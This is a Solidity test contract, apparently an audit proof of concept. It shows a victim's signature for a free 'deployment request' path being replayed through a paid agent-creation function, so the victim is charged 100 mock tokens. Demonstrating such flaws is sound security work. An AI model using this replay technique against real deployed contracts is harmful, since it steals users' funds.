// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss", 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = vm.addr(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim(victim);

        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory serverURL = "https://server";

        // Victim signs a deployment-request digest, intending the free
        // createProjectIDAndDeploymentRequestWithSig path.
        bytes memory sig = _sign(pk, pid, proposal, serverURL);

        uint256 beforeBal = mockToken.balanceOf(victim);

        // Attacker replays the same signature through the paid variant,
        // forcing the victim to pay CREATE_AGENT_OP.
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), serverURL, address(mockToken), sig
        );

        uint256 afterBal = mockToken.balanceOf(victim);
        assertEq(beforeBal - afterBal, 100e18, "victim did not lose fee");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim(address victim) private {
        mockToken.mint(victim, 100e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(
        uint256 pk,
        bytes32 pid,
        string memory proposal,
        string memory serverURL
    ) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
